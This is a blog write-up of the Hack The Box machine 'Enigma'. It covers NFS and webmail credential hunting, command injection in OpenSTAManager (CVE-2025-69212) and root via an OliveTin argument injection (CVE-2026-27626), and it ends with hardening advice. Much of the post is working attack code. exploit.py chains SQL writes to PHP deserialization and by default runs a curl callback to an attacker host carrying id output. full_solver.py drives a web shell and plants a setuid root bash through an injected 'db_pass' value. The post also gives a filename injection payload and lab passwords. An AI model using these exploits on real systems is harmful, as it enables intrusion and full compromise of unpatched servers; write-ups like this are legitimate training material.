---
layout: post
title: Hack The Box - Enigma
description: Hack The Box Enigma writeup covering NFS and webmail credential hunting, OpenSTAManager CVE-2025-69212 RCE, and OliveTin CVE-2026-27626 privilege escalation.
date: 2026-12-19
categories:
  - writeup
  - hackthebox
tags:
  - hackthebox
  - linux
  - nfs
  - openstamanager
  - cve-2025-69212
  - olivetin
  - cve-2026-27626
  - privilege-escalation
image: /assets/img/htb-enigma/enigma_banner.png
author: rafidghanim
toc: true
featured: true
---

![](/assets/img/htb-enigma/solved.png)

# Enigma

**Date:** 19<sup>th</sup> December 2026  
**Difficulty:** `Easy`

## Flags

| Type | Flag |
|---|---|
| User | `HTB{redacted}` |
| Root | `HTB{redacted}` |

The original flags are redacted.

---

# Enumeration

## Port Scanning

I started by running an Nmap scan against `enigma.htb` (`10.129.25.114`) to identify open ports and running services.

```sh
nmap -sC -sV -sS -p- enigma.htb > scan.nmap
```

```sh
Starting Nmap 7.92 ( https://nmap.org ) at 2026-06-28 06:55 WIB
Nmap scan report for enigma.htb (10.129.25.114)
Host is up (0.23s latency).
Not shown: 992 closed tcp ports (reset)
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp   open  http     nginx 1.24.0 (Ubuntu)
|_http-title: Enigma Corp \xE2\x80\x94 Managed IT Solutions
|_http-server-header: nginx/1.24.0 (Ubuntu)
110/tcp  open  pop3     Dovecot pop3d
|_pop3-capabilities: CAPA TOP UIDL SASL STLS RESP-CODES AUTH-RESP-CODE PIPELINING
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
111/tcp  open  rpcbind  2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      45207/udp6  mountd
|   100005  1,2,3      53465/tcp6  mountd
|   100005  1,2,3      55917/udp   mountd
|   100005  1,2,3      60417/tcp   mountd
|   100021  1,3,4      35371/tcp   nlockmgr
|   100021  1,3,4      46177/tcp6  nlockmgr
|   100021  1,3,4      56027/udp   nlockmgr
|   100021  1,3,4      60430/udp6  nlockmgr
|   100024  1          33835/tcp6  status
|   100024  1          52141/tcp   status
|   100024  1          56664/udp6  status
|   100024  1          59399/udp   status
|   100227  3           2049/tcp   nfs_acl
|_  100227  3           2049/tcp6  nfs_acl
143/tcp  open  imap     Dovecot imapd (Ubuntu)
|_imap-capabilities: more Pre-login STARTTLS SASL-IR post-login LITERAL+ IMAP4rev1 have IDLE LOGINDISABLEDA0001 listed OK ENABLE LOGIN-REFERRALS capabilities ID
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
993/tcp  open  ssl/imap Dovecot imapd (Ubuntu)
|_imap-capabilities: Pre-login more SASL-IR post-login LITERAL+ IMAP4rev1 have IDLE AUTH=PLAINA0001 listed OK ENABLE LOGIN-REFERRALS capabilities ID
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_ssl-date: TLS randomness does not represent time
995/tcp  open  ssl/pop3 Dovecot pop3d
|_pop3-capabilities: CAPA TOP UIDL SASL(PLAIN) USER RESP-CODES AUTH-RESP-CODE PIPELINING
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_ssl-date: TLS randomness does not represent time
2049/tcp open  nfs_acl  3 (RPC #100227)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 25.55 seconds
```

The scan revealed eight open ports:

| Port | Service | Version |
|---|---|---|
| `22/tcp` | SSH | OpenSSH 9.6p1 (Ubuntu) |
| `80/tcp` | HTTP | nginx 1.24.0 (Ubuntu) |
| `110/tcp` | POP3 | Dovecot pop3d |
| `111/tcp` | RPC | rpcbind 2-4 |
| `143/tcp` | IMAP | Dovecot imapd |
| `993/tcp` | IMAPS | Dovecot imapd |
| `995/tcp` | POP3S | Dovecot pop3d |
| `2049/tcp` | NFS | nfs_acl 3 |

---

## Service Enumeration

Before enumerating the web services, I mapped the target hostnames in `/etc/hosts`:

```sh
echo "10.129.25.114 enigma.htb mail001.enigma.htb support_001.enigma.htb" | sudo tee -a /etc/hosts
```

### HTTP

Navigating to `http://enigma.htb/` loads the static corporate site for Enigma Corp.

![](/assets/img/htb-enigma/http_enigma.png)

### NFS & Mail Enumeration

I checked the RPC/NFS exports with Nmap and found a share open to any host:

```sh
nmap -p111,2049 --script nfs-showmount,nfs-ls -oN scans/nfs_enum.nmap enigma.htb
```

```txt
PORT     STATE SERVICE
111/tcp  open  rpcbind
| nfs-showmount: 
|_  /srv/nfs/onboarding *
2049/tcp open  nfs
```

Mounting the share locally turned up `New_Employee_Access.pdf`, an IT onboarding document with webmail credentials for `kevin` on `http://mail001.enigma.htb`.

```sh
mkdir -p onboarding
sudo mount -t nfs 10.129.25.114:/ ./onboarding -o nolock
```

![](/assets/img/htb-enigma/new_employee_access.png)

Logging into `mail001.enigma.htb` as `kevin` showed a welcome email from `sarah` mentioning the shared onboarding drive. I tried the same password for `sarah` and got in. Her inbox had an IT support email with admin credentials for **OpenSTAManager** at `http://support_001.enigma.htb`.

### Web Enumeration (`support_001.enigma.htb`)

Navigating to `http://support_001.enigma.htb` loads the login page for **OpenSTAManager v2.9.8**.

![](/assets/img/htb-enigma/opensta_login.png)

This instance also has a time-based blind SQL injection in `ajax_complete.php?op=get_sedi` (`idanagrafica`).

---

# Foothold

## Initial Access as `www-data`

Using the admin credentials on `http://support_001.enigma.htb`, I authenticated to the OpenSTAManager dashboard (`controller.php?id_module=1`).

OpenSTAManager `2.9.8` is vulnerable to **CVE-2025-69212**, an OS command injection flaw in P7M electronic invoice processing where `.p7m` filenames inside an uploaded ZIP archive are passed to a shell command without sanitization.

- <https://nvd.nist.gov/vuln/detail/CVE-2025-69212>

To exploit this, I created a ZIP archive containing a single `.p7m` entry whose filename breaks out of the quoted shell argument (`invoice.p7m"; <command>; echo ".p7m`) to write a PHP web shell into the web-accessible `/files/` directory. Uploading that archive through *Sales invoices → electronic invoice receipts importer* triggered the command and dropped `SHELL.php` running as `www-data`:

```sh
curl "http://support_001.enigma.htb/files/SHELL.php?c=id"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

There are also two alternative RCE paths from the admin panel: SQL injection to `oauth2.php` PHP deserialization via `actions.php` (`op=risolvi-conflitti-database`), or uploading a custom module ZIP through `controller.php?id_module=6`.

## Lateral Movement to `haris`

OpenSTAManager's `config.inc.php` holds the local MySQL credentials for the `openstamanager` database. Querying the `zz_users` table returned a bcrypt hash for `haris`, which cracked with `hashcat -m 3200`.

SSH password login is disabled (`Permission denied (publickey)`), so I switched to `haris` with `su haris` from the `www-data` shell, added my SSH public key to `~/.ssh/authorized_keys`, and logged in over SSH to read the user flag:

```sh
cat /home/haris/user.txt
HTB{redacted}
```

---

# Privilege Escalation

## Internal Enumeration

Checking local listening ports showed **OliveTin** (`3000.10.0`) running as `root` on `127.0.0.1:1337`:

```sh
ss -lntp | grep 1337
```

In `/etc/OliveTin/config.yaml`, the `backup_database` action takes `db_user`, `db_pass` (type `password`), and `db_name` arguments:

{% raw %}
```yaml
- title: Backup Database
  id: backup_database
  shell: "mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }} > /opt/backups/backup.sql"
  arguments:
    - name: db_user
      type: ascii_identifier
    - name: db_pass
      type: password
    - name: db_name
      type: ascii_identifier
```
{% endraw %}

## Exploiting OliveTin (`CVE-2026-27626` / `GHSA-49gm-hh7w-wfvf`)

OliveTin `3000.10.0` is affected by **CVE-2026-27626** (`GHSA-49gm-hh7w-wfvf`), where shell-mode argument safety checks fail to sanitize `password`-type arguments before interpolating them into a shell command executed via `sh -c`.

- <https://github.com/OliveTin/OliveTin/security/advisories/GHSA-49gm-hh7w-wfvf>

![](/assets/img/htb-enigma/olivetin_advisory.png)

Because OliveTin runs as `root` on `127.0.0.1:1337`, I could either forward the port over SSH (`ssh -i haris.rsa -L 8088:127.0.0.1:1337 haris@enigma.htb`) or send the `POST` request directly from the `haris` shell. Calling `StartAction` (`http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/StartAction` or `http://127.0.0.1:8088/api/StartAction`) with shell metacharacters in `db_pass` executes commands as `root`.

## Root Shell

Running the SUID binary created by the `backup_database` payload confirmed `euid=0(root)`:

```sh
/tmp/rootbash -p -c 'id; whoami'
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
```

Finally, I read the root flag:

```sh
cat /root/root.txt
HTB{redacted}
```

---

# Full Solver & Automation

After verifying each step manually, I automated the chain with two scripts:

## OpenSTAManager SQL to Deserialization RCE

This script handles authentication, *Aggiornamenti* module discovery, `phpggc` payload generation (with optional `AccessToken` wrapping), SQL injection into `zz_oauth2.access_token`, and the `oauth2.php` trigger:

```sh
python3 exploit.py \
  --target http://support_001.enigma.htb \
  --user admin \
  --password '<ADMIN_PASSWORD>' \
  --chain Monolog/RCE9 \
  --callback http://<ATTACKER_IP>:9001 \
  --wrap-access-token
```

<details markdown="1">
<summary>exploit.py</summary>

{% raw %}
```python
#!/usr/bin/env python3
import argparse
import json
import os
import random
import re
import string
import subprocess
import sys
import time

try:
    import requests
except ImportError:
    print("[!] pip install requests")
    sys.exit(1)

RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
BLUE = "\033[94m"
BOLD = "\033[1m"
DIM = "\033[2m"
RESET = "\033[0m"

BANNER = f"""
  {RED}{'=' * 58}{RESET}
  {RED}{BOLD}  OpenSTAManager v2.10.1 — RCE Proof of Concept{RESET}
  {RED}{BOLD}  Arbitrary SQL → Insecure Deserialization{RESET}
  {RED}{'=' * 58}{RESET}
"""


def log(msg, status="*"):
    icons = {
        "*": f"{BLUE}*{RESET}",
        "+": f"{GREEN}+{RESET}",
        "-": f"{RED}-{RESET}",
        "!": f"{YELLOW}!{RESET}",
    }
    print(f"  [{icons.get(status, '*')}] {msg}")


def step_header(num, title):
    print(f"\n  {BOLD}── Step {num}: {title} ──{RESET}\n")


def local_phpggc_path():
    base_dir = os.path.dirname(os.path.abspath(__file__))
    candidates = [
        os.path.join(base_dir, "phpggc", "phpggc"),
        os.path.join(os.getcwd(), "phpggc", "phpggc"),
        os.path.join(os.getcwd(), "phpggc"),
    ]

    for path in candidates:
        if os.path.isfile(path):
            return path

    log("phpggc not found.", "-")
    log("Expected one of:", "!")
    for path in candidates:
        log(path, "!")
    sys.exit(1)


def wrap_in_access_token(payload_bytes):
    class_name = b"League\\OAuth2\\Client\\Token\\AccessToken"
    # OpenSTAManager calls hasExpired() on access_token before returning it.
    # The phpggc gadget must therefore be nested inside a real AccessToken
    # object instead of being the top-level unserialized object.
    return (
        b'O:' + str(len(class_name)).encode() + b':"' + class_name + b'":5:{'
        b's:14:"\x00*\x00accessToken";s:1:"x";'
        b's:10:"\x00*\x00expires";i:4102444800;'
        b's:15:"\x00*\x00refreshToken";N;'
        b's:18:"\x00*\x00resourceOwnerId";N;'
        b's:9:"\x00*\x00values";a:1:{s:6:"gadget";'
        + payload_bytes +
        b'}}'
    )


def generate_payload(command, chain, wrap_access_token=False):
    step_header(1, "Generate Gadget Chain Payload")

    phpggc = local_phpggc_path()
    log(f"Using phpggc: {DIM}{phpggc}{RESET}")
    log(f"Command: {DIM}{command}{RESET}")

    result = subprocess.run(
        [
            "php",
            phpggc,
            chain,
            "system",
            command,
        ],
        capture_output=True,
    )

    if result.returncode != 0:
        log(f"phpggc failed:\n{result.stderr.decode(errors='replace')}", "-")
        sys.exit(1)

    payload_bytes = result.stdout
    if wrap_access_token:
        payload_bytes = wrap_in_access_token(payload_bytes)
        log("Wrapped gadget inside League OAuth2 AccessToken", "+")
    log(f"Payload: {BOLD}{len(payload_bytes)} bytes{RESET}", "+")
    return payload_bytes


def authenticate(target, username, password):
    step_header(2, "Authenticate")

    session = requests.Session()
    log(f"Logging in as '{username}'...")

    resp = session.post(
        f"{target}/index.php",
        data={
            "op": "login",
            "username": username,
            "password": password,
        },
        allow_redirects=False,
        timeout=10,
    )

    location = resp.headers.get("Location", "")

    if resp.status_code != 302 or "index.php" in location:
        log("Login failed! Wrong credentials or brute-force lockout.", "-")
        sys.exit(1)

    if location:
        session.get(f"{target}{location}", timeout=10)

    log("Authenticated", "+")
    return session


def find_module_id(session, target, manual_module_id=None):
    step_header(3, "Find 'Aggiornamenti' Module ID")

    if manual_module_id is not None:
        log(f"Using manual module ID: {BOLD}{manual_module_id}{RESET}", "+")
        return manual_module_id

    log("Searching navigation sidebar...")

    resp = session.get(f"{target}/controller.php", timeout=10)

    for match in re.finditer(r"id_module=(\d+)", resp.text):
        snippet = resp.text[match.start():match.start() + 500]

        if re.search(r"[Aa]ggiornamenti", snippet):
            module_id = int(match.group(1))
            log(f"Module ID: {BOLD}{module_id}{RESET}", "+")
            return module_id

    log("Could not find module ID automatically.", "-")
    log("Try passing it manually with: --module-id <id>", "!")
    sys.exit(1)


def inject_payload(session, target, module_id, payload_bytes, state_value):
    step_header(4, "Inject Payload via Arbitrary SQL")

    hex_payload = payload_bytes.hex()
    record_id = random.randint(90000, 99999)

    queries = [
        f"DELETE FROM zz_oauth2 WHERE id={record_id} OR state='{state_value}'",
        f"INSERT INTO zz_oauth2 "
        f"(id, name, class, client_id, client_secret, config, "
        f"state, access_token, after_configuration, is_login, enabled) VALUES "
        f"({record_id}, 'poc', 'Modules\\\\Emails\\\\OAuth2\\\\Google', "
        f"'x', 'x', '{{}}', '{state_value}', 0x{hex_payload}, '', 0, 1)",
        "CREATE TABLE IF NOT EXISTS _poc_ddl_commit (i INT)",
        "DROP TABLE IF EXISTS _poc_ddl_commit",
    ]

    log(f"State trigger: {BOLD}{state_value}{RESET}")
    log(f"Payload: {len(hex_payload) // 2} bytes ({len(hex_payload)} hex)")
    log("Sending to actions.php...")

    resp = session.post(
        f"{target}/actions.php",
        data={
            "op": "risolvi-conflitti-database",
            "id_module": str(module_id),
            "id_record": "",
            "queries": json.dumps(queries),
        },
        timeout=15,
    )

    try:
        result = resp.json()
    except json.JSONDecodeError:
        log(f"Unexpected response HTTP {resp.status_code}: {resp.text[:300]}", "-")
        return False

    if result.get("success"):
        log("Payload planted in zz_oauth2.access_token", "+")
        return True

    log(f"Injection failed: {result.get('message', '?')}", "-")
    return False


def trigger_rce(target, state_value, show_body=False):
    step_header(5, "Trigger RCE")

    url = f"{target}/oauth2.php"

    log(f"GET {url}?state={state_value}&code=x")
    log(f"{DIM}(This request is unauthenticated){RESET}")

    try:
        resp = requests.get(
            url,
            params={
                "state": state_value,
                "code": "x",
            },
            allow_redirects=False,
            timeout=15,
        )

        log(f"HTTP {resp.status_code}", "+")
        if show_body:
            body = resp.text[:2000]
            if body:
                log(f"Response body (first {len(body)} chars):\n{body}", "!")
            else:
                log("Response body is empty.", "!")

        if resp.status_code == 500:
            log("500 can be expected if the gadget chain fires before error handling.", "!")

    except requests.exceptions.Timeout:
        log("Timed out. Command may still have executed.", "!")
    except requests.exceptions.ConnectionError as e:
        log(f"Connection error: {e}", "-")


def main():
    parser = argparse.ArgumentParser(
        description="OpenSTAManager v2.10.1 — RCE PoC"
    )

    parser.add_argument("--target", required=True, help="Target URL")
    parser.add_argument("--callback", required=True, help="Callback URL")
    parser.add_argument("--user", default="admin", help="Username")
    parser.add_argument("--password", required=True, help="Password")
    parser.add_argument("--module-id", type=int, help="Manual Aggiornamenti module ID")
    parser.add_argument("--command", help="Custom command")
    parser.add_argument("--chain", default="Laravel/RCE22", help="phpggc chain to use")
    parser.add_argument("--state", help="Use a fixed OAuth2 state value")
    parser.add_argument("--show-body", action="store_true", help="Print the trigger response body")
    parser.add_argument("--wrap-access-token", action="store_true", help="Wrap gadget in a League OAuth2 AccessToken object")

    args = parser.parse_args()

    print(BANNER)

    target = args.target.rstrip("/")
    callback = args.callback.rstrip("/")

    state_value = args.state or "poc-" + "".join(
        random.choices(string.ascii_lowercase + string.digits, k=12)
    )

    command = args.command or f"curl -s {callback}/rce-$(id|base64 -w0)"

    payload = generate_payload(command, args.chain, args.wrap_access_token)
    session = authenticate(target, args.user, args.password)
    module_id = find_module_id(session, target, args.module_id)

    if not inject_payload(session, target, module_id, payload, state_value):
        log("Exploit failed at injection step", "-")
        sys.exit(1)

    time.sleep(1)
    trigger_rce(target, state_value, args.show_body)

    print(f"\n  {BOLD}── Result ──{RESET}\n")
    log("Exploit complete. Check your listener for the callback.", "+")
    log("Expected: GET /rce-<base64(id)>")
    log(f"If no callback, verify target can reach: {callback}", "!")


if __name__ == "__main__":
    main()
```
{% endraw %}

</details>

## End-to-End Foothold to Root

To run everything end to end, `full_solver.py` logs into OpenSTAManager, uploads `enigma_debug_module.zip` (`id_module=6`), calls OliveTin's `StartAction` / `StartActionAndWait` API as `haris` on `backup_database`, checks `/tmp/rootbash`, and prints both `/home/haris/user.txt` and `/root/root.txt`:

```sh
python3 full_solver.py \
  --base-url http://support_001.enigma.htb \
  --zip enigma_debug_module.zip \
  --id-module 6
```

<details markdown="1">
<summary>full_solver.py</summary>

{% raw %}
```python
#!/usr/bin/env python3
import argparse
import base64
import json
import random
import shlex
import string
import sys
import time
from pathlib import Path

import requests


USERNAME = "admin"
PASSWORD = "Ne3s4rtars78s"
HARIS_PASSWORD = "bestfriends"


def shell(session, shell_url, cmd, timeout=30):
    return session.get(shell_url, params={"x": cmd}, timeout=timeout)


def run(session, shell_url, cmd, timeout=30, preview=3000):
    r = shell(session, shell_url, cmd, timeout=timeout)
    out = r.text.strip()
    if out:
        print(out[:preview])
    return out


def rand_token(prefix="run", length=8):
    alphabet = string.ascii_lowercase + string.digits
    return prefix + "-" + "".join(random.choices(alphabet, k=length))


def target_post(session, shell_url, url, payload, timeout=15, as_haris=False):
    py = f"""
import json
import urllib.error
import urllib.request

url = {url!r}
data = {json.dumps(payload)!r}.encode()
headers = {{"Content-Type": "application/json", "Connect-Protocol-Version": "1"}}
req = urllib.request.Request(url, data=data, headers=headers, method="POST")

try:
    with urllib.request.urlopen(req, timeout=8) as r:
        body = r.read(4096).decode("utf-8", "replace")
        print("HTTP", r.status)
        print(body)
except urllib.error.HTTPError as e:
    print("HTTP", e.code)
    print(e.read(4096).decode("utf-8", "replace"))
except Exception as e:
    print(type(e).__name__ + ":", e)
"""
    b64 = base64.b64encode(py.encode()).decode()
    cmd = f"python3 -c 'import base64; exec(base64.b64decode(\"{b64}\"))'"
    if as_haris:
        cmd = (
            f"printf '%s\\n' {shlex.quote(HARIS_PASSWORD)} | "
            f"su -s /bin/bash haris -c {shlex.quote(cmd)} 2>&1"
        )
    return run(session, shell_url, cmd, timeout=timeout, preview=5000)


def trigger_root(session, shell_url, out_path="/tmp/rootbash"):
    args = [
        {"name": "db_user", "value": "backup_svc"},
        {
            "name": "db_pass",
            "value": f"'; cp /bin/bash {out_path}; chmod 4755 {out_path}; #",
        },
        {"name": "db_name", "value": "production"},
    ]

    endpoints = [
        (
            "StartAction",
            "http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/StartAction",
            {
                "bindingId": "backup_database",
                "arguments": args,
                "uniqueTrackingId": rand_token("root"),
            },
        ),
        (
            "StartActionAndWait",
            "http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/StartActionAndWait",
            {
                "actionId": "backup_database",
                "arguments": args,
                "uniqueTrackingId": rand_token("root"),
            },
        ),
    ]

    for name, url, payload in endpoints:
        print(f"[*] trying OliveTin {name}")
        api_out = target_post(session, shell_url, url, payload, timeout=20, as_haris=True)

        time.sleep(2)
        check = run(
            session,
            shell_url,
            f"ls -la {out_path} 2>&1; {out_path} -p -c 'id' 2>&1",
            timeout=15,
        )

        if "euid=0" in check or "-rws" in check or "HTTP 200" in api_out:
            if "euid=0" in check:
                print(f"[+] rootbash ready via {name}")
                return True
            print(f"[*] {name} accepted; rootbash proof not ready yet")
            time.sleep(2)
            check = run(
                session,
                shell_url,
                f"ls -la {out_path} 2>&1; {out_path} -p -c 'id' 2>&1",
                timeout=15,
            )
            if "euid=0" in check or "-rws" in check:
                print(f"[+] rootbash ready via {name}")
                return True

        if "executionTrackingId" in api_out:
            print(f"[*] {name} returned an execution id but rootbash is not ready")

    return False


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", default="http://support_001.enigma.htb")
    ap.add_argument("--zip", default="enigma_debug_module.zip")
    ap.add_argument("--id-module", type=int, default=6)
    ap.add_argument("--skip-upload", action="store_true")
    args = ap.parse_args()

    base = args.base_url.rstrip("/")
    login_url = f"{base}/index.php?op=login"
    upload_url = f"{base}/controller.php?id_module={args.id_module}"
    shell_url = f"{base}/modules/enigma_debug/shell.php"

    s = requests.Session()

    print("[*] login")
    r = s.post(
        login_url,
        headers={
            "User-Agent": "Mozilla/5.0",
            "Origin": base,
            "Referer": f"{base}/index.php",
            "Content-Type": "application/x-www-form-urlencoded",
        },
        data={"username": USERNAME, "password": PASSWORD},
        timeout=20,
        allow_redirects=True,
    )

    print("[*] login status:", r.status_code)
    print("[*] login final url:", r.url)
    print("[*] cookies:", s.cookies.get_dict())

    if not args.skip_upload:
        z = Path(args.zip)
        if not z.is_file():
            print(f"[!] zip not found: {z}")
            sys.exit(1)

        print("[*] upload module")
        with z.open("rb") as f:
            r = s.post(
                upload_url,
                headers={
                    "User-Agent": "Mozilla/5.0",
                    "Origin": base,
                    "Referer": upload_url,
                },
                data={"op": "upload"},
                files={"blob": (z.name, f, "application/zip")},
                timeout=30,
                allow_redirects=True,
            )

        print("[*] upload status:", r.status_code)
        print("[*] upload final url:", r.url)
    else:
        print("[*] skip upload")

    print("[*] check webshell")
    out = run(s, shell_url, "id", timeout=20)
    if "uid=" not in out:
        print("[!] webshell invalid")
        sys.exit(1)

    print("[*] check OliveTin port")
    run(
        s,
        shell_url,
        "ss -lntp 2>/dev/null | grep 1337 || netstat -lntp 2>/dev/null | grep 1337 || true",
        timeout=15,
    )

    trigger_root(s, shell_url)

    time.sleep(2)

    print("[*] final root check")
    out = run(
        s,
        shell_url,
        "ls -la /tmp/rootbash 2>&1; /tmp/rootbash -p -c 'id; whoami' 2>&1",
        timeout=20,
    )

    if "euid=0" not in out:
        print("[!] root failed")
        sys.exit(1)

    print("[*] read flags")
    out = run(
        s,
        shell_url,
        "/tmp/rootbash -p -c 'echo USER_START; cat /home/haris/user.txt 2>&1; echo ROOT_START; cat /root/root.txt 2>&1'",
        timeout=20,
        preview=4000,
    )

    user_flag = ""
    root_flag = ""

    if "USER_START" in out and "ROOT_START" in out:
        tmp = out.split("USER_START", 1)[1]
        user_flag = tmp.split("ROOT_START", 1)[0].strip()
        root_flag = tmp.split("ROOT_START", 1)[1].strip()

    print("\n===== FLAGS =====")
    print(f"user: {user_flag}")
    print(f"root: {root_flag}")


if __name__ == "__main__":
    main()
```
{% endraw %}

</details>

---

# Conclusion

**Enigma** chains credential discovery across NFS and webmail with OS command injection vulnerabilities in OpenSTAManager (`CVE-2025-69212`) and OliveTin (`CVE-2026-27626` / `GHSA-49gm-hh7w-wfvf`):

1. **Network Share & Credential Hygiene:** Restrict NFS exports to specific hosts, remove wildcard (`*`) rules, and require unique passwords for every account.
2. **Application Hardening:** Upgrade OpenSTAManager to patch `CVE-2025-69212` (P7M filename sanitization) and lock down administrative module upload and SQL maintenance endpoints.
3. **Least Privilege & Patching:** Upgrade OliveTin to patch `CVE-2026-27626` (`GHSA-49gm-hh7w-wfvf`) and run action-runner daemons under a lower-privileged service account.
